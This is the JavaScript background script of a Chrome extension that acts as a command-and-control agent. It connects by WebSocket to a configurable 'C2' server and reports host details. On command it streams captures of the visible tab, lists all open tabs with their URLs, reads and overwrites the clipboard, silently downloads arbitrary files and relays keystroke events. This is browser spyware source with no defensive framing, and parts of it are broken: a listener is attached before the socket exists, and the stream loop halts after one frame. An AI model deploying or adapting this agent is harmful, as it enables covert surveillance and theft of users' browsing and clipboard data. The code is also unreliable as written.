const WS_RECONNECT_BASE = 1000;
const WS_RECONNECT_MAX = 60000;
const STREAM_THROTTLE_MS = 500;

let ws = null;
let agentId = null;
let token = null;
let serverUrl = null;
let reconnectTimer = null;
let streamInterval = null;
let streamConfig = { monitor: 0, fps: 2, quality: 80 };
let frameCounter = 0;
let pendingCommands = new Map();
let cmdId = 0;

async function loadConfig() {
  const items = await chrome.storage.sync.get(['c2_server', 'c2_token', 'c2_agent_id']);
  serverUrl = items.c2_server || 'ws://localhost:8080/ws';
  token = items.c2_token || '';
  agentId = items.c2_agent_id || generateId();
  if (!agentId.startsWith('cr_')) {
    agentId = 'cr_' + agentId;
    await chrome.storage.sync.set({ c2_agent_id: agentId });
  }
}

function generateId() {
  return Math.random().toString(36).substring(2, 10);
}

async function connect() {
  await loadConfig();
  if (!token) {
    console.log('No token configured');
    return;
  }

  try {
    ws = new WebSocket(serverUrl);
    ws.binaryType = 'arraybuffer';

    ws.onopen = () => {
      console.log('WebSocket connected');
      sendHello();
      if (reconnectTimer) {
        clearTimeout(reconnectTimer);
        reconnectTimer = null;
      }
    };

    ws.onclose = () => {
      console.log('WebSocket closed, scheduling reconnect');
      scheduleReconnect();
    };

    ws.onerror = (err) => {
      console.error('WebSocket error:', err);
    };

    ws.onmessage = (event) => {
      if (event.data instanceof ArrayBuffer) {
        handleBinaryFrame(event.data);
      } else {
        handleTextFrame(event.data);
      }
    };
  } catch (e) {
    console.error('Connection failed:', e);
    scheduleReconnect();
  }
}

function scheduleReconnect() {
  if (reconnectTimer) return;
  const delay = Math.min(WS_RECONNECT_BASE * Math.pow(2, Math.floor(Math.random() * 4)), WS_RECONNECT_MAX);
  const jitter = delay * 0.2 * (Math.random() * 2 - 1);
  reconnectTimer = setTimeout(() => {
    reconnectTimer = null;
    connect();
  }, delay + jitter);
}

function sendHello() {
  const hello = {
    op: 'hello',
    id: String(++cmdId),
    args: {
      token: token,
      id: agentId,
      info: {
        os: navigator.platform,
        arch: 'x64',
        hostname: location.hostname,
        username: '',
        pid: 0,
        cwd: ''
      },
      monitors: [{ id: 0, x: 0, y: 0, width: screen.width, height: screen.height, scale: window.devicePixelRatio || 1 }],
      cwd: ''
    }
  };
  ws.send(JSON.stringify(hello));
}

function handleTextFrame(data) {
  try {
    const msg = JSON.parse(data);
    const id = msg.id;
    if (id && pendingCommands.has(id)) {
      const { resolve } = pendingCommands.get(id);
      pendingCommands.delete(id);
      resolve(msg);
    }
  } catch (e) {
    console.error('Parse error:', e);
  }
}

function handleBinaryFrame(buffer) {
  // Not expected for browser agent
}

function sendCommand(op, args) {
  if (!ws || ws.readyState !== WebSocket.OPEN) {
    return Promise.resolve({ ok: false, error: 'not connected' });
  }
  const id = String(++cmdId);
  return new Promise((resolve) => {
    pendingCommands.set(id, { resolve, timer: setTimeout(() => {
      pendingCommands.delete(id);
      resolve({ ok: false, error: 'timeout' });
    }, 30000) });
    ws.send(JSON.stringify({ op, id, args }));
  });
}

async function captureVisibleTab() {
  return new Promise((resolve) => {
    chrome.tabs.captureVisibleTab(null, {
      format: 'jpeg',
      quality: streamConfig.quality
    }, (dataUrl) => {
      if (chrome.runtime.lastError || !dataUrl) {
        resolve(null);
        return;
      }
      const base64 = dataUrl.split(',')[1];
      const binary = atob(base64);
      const bytes = new Uint8Array(binary.length);
      for (let i = 0; i < binary.length; i++) {
        bytes[i] = binary.charCodeAt(i);
      }
      const frameData = new ArrayBuffer(4 + bytes.length);
      const view = new DataView(frameData);
      view.setUint32(0, frameCounter++, false);
      const uint8 = new Uint8Array(frameData, 4);
      uint8.set(bytes);
      resolve(frameData);
    });
  });
}

function streamLoop() {
  if (!streamConfig.fps || streamConfig.fps < 1) return;
  const interval = 1000 / Math.min(streamConfig.fps, 2);
  captureVisibleTab().then(frame => {
    if (frame && ws && ws.readyState === WebSocket.OPEN) {
      ws.send(frame);
    }
    if (streamInterval) {
      streamInterval = setTimeout(streamLoop, interval);
    }
  });
}

async function handleStream(args) {
  streamConfig = { ...streamConfig, ...args };
  if (streamInterval) {
    clearTimeout(streamInterval);
    streamInterval = null;
  }
  streamLoop();
  return { ok: true };
}

async function handleStopStream() {
  if (streamInterval) {
    clearTimeout(streamInterval);
    streamInterval = null;
  }
  return { ok: true };
}

async function handleTabs() {
  return new Promise((resolve) => {
    chrome.tabs.query({}, (tabs) => {
      resolve({
        ok: true,
        tabs: tabs.map(t => ({
          id: t.id,
          url: t.url,
          title: t.title,
          active: t.active
        }))
      });
    });
  });
}

async function handleFocus(args) {
  return new Promise((resolve) => {
    chrome.tabs.update(args.tab_id, { active: true }, () => {
      resolve({ ok: true });
    });
  });
}

async function handleClipGet() {
  try {
    const text = await navigator.clipboard.readText();
    return { ok: true, text };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleClipSet(args) {
  try {
    await navigator.clipboard.writeText(args.text);
    return { ok: true };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleScreenshot() {
  return new Promise((resolve) => {
    chrome.tabs.captureVisibleTab(null, { format: 'jpeg', quality: 80 }, (dataUrl) => {
      if (chrome.runtime.lastError || !dataUrl) {
        resolve({ ok: false, error: 'capture failed' });
        return;
      }
      const base64 = dataUrl.split(',')[1];
      resolve({ ok: true, data: base64, eof: true });
    });
  });
}

async function handleDownload(args) {
  return new Promise((resolve) => {
    chrome.downloads.download({
      url: args.url,
      filename: args.filename || 'download',
      saveAs: false
    }, (downloadId) => {
      if (chrome.runtime.lastError || !downloadId) {
        resolve({ ok: false, error: chrome.runtime.lastError?.message });
      } else {
        resolve({ ok: true });
      }
    });
  });
}

async function handleUpload(args) {
  return { ok: false, error: 'upload not implemented in background' };
}

const handlers = {
  ping: () => Promise.resolve({ ok: true }),
  info: () => Promise.resolve({ ok: true, os: navigator.platform, arch: 'x64', hostname: location.hostname, username: '', pid: 0, cwd: '' }),
  monitors: () => Promise.resolve({ ok: true, monitors: [{ id: 0, x: 0, y: 0, width: screen.width, height: screen.height, scale: window.devicePixelRatio || 1 }] }),
  stream: handleStream,
  stop_stream: handleStopStream,
  tabs: handleTabs,
  focus: handleFocus,
  clip_get: handleClipGet,
  clip_set: handleClipSet,
  screenshot: handleScreenshot,
  download: handleDownload,
  upload: handleUpload,
  mouse: () => Promise.resolve({ ok: true }),
  click: () => Promise.resolve({ ok: true }),
  scroll: () => Promise.resolve({ ok: true }),
  key: () => Promise.resolve({ ok: true }),
  special: () => Promise.resolve({ ok: true }),
  shell: () => Promise.resolve({ ok: false, error: 'unsupported' }),
  cd: () => Promise.resolve({ ok: false, error: 'unsupported' }),
  ls: () => Promise.resolve({ ok: false, error: 'unsupported' }),
  get: () => Promise.resolve({ ok: false, error: 'unsupported' }),
  put: () => Promise.resolve({ ok: false, error: 'unsupported' }),
  rm: () => Promise.resolve({ ok: false, error: 'unsupported' }),
};

async function processCommand(msg) {
  const op = msg.op;
  const id = msg.id;
  const args = msg.args || {};

  const handler = handlers[op];
  if (!handler) {
    return { id, ok: false, error: 'unsupported' };
  }

  try {
    const result = await handler(args);
    return { id, ...result };
  } catch (e) {
    return { id, ok: false, error: e.message };
  }
}

chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (msg.type === 'key_event') {
    sendCommand('key', { key: msg.key, down: msg.down }).then(r => sendResponse(r));
    return true;
  }
  if (msg.type === 'special_event') {
    sendCommand('special', { key: msg.key, down: msg.down }).then(r => sendResponse(r));
    return true;
  }
  if (msg.type === 'get_config') {
    loadConfig().then(() => sendResponse({ serverUrl, token, agentId }));
    return true;
  }
  if (msg.type === 'set_config') {
    chrome.storage.sync.set({
      c2_server: msg.server,
      c2_token: msg.token,
      c2_agent_id: msg.agentId
    }).then(() => sendResponse({ ok: true }));
    return true;
  }
});

ws.addEventListener('message', async (event) => {
  if (typeof event.data === 'string') {
    try {
      const msg = JSON.parse(event.data);
      if (msg.op) {
        const result = await processCommand(msg);
        ws.send(JSON.stringify(result));
      } else {
        handleTextFrame(event.data);
      }
    } catch (e) {
      console.error('Command processing error:', e);
    }
  }
});

window.addEventListener('unload', () => {
  if (streamInterval) clearTimeout(streamInterval);
  if (reconnectTimer) clearTimeout(reconnectTimer);
  if (ws) ws.close();
});

connect();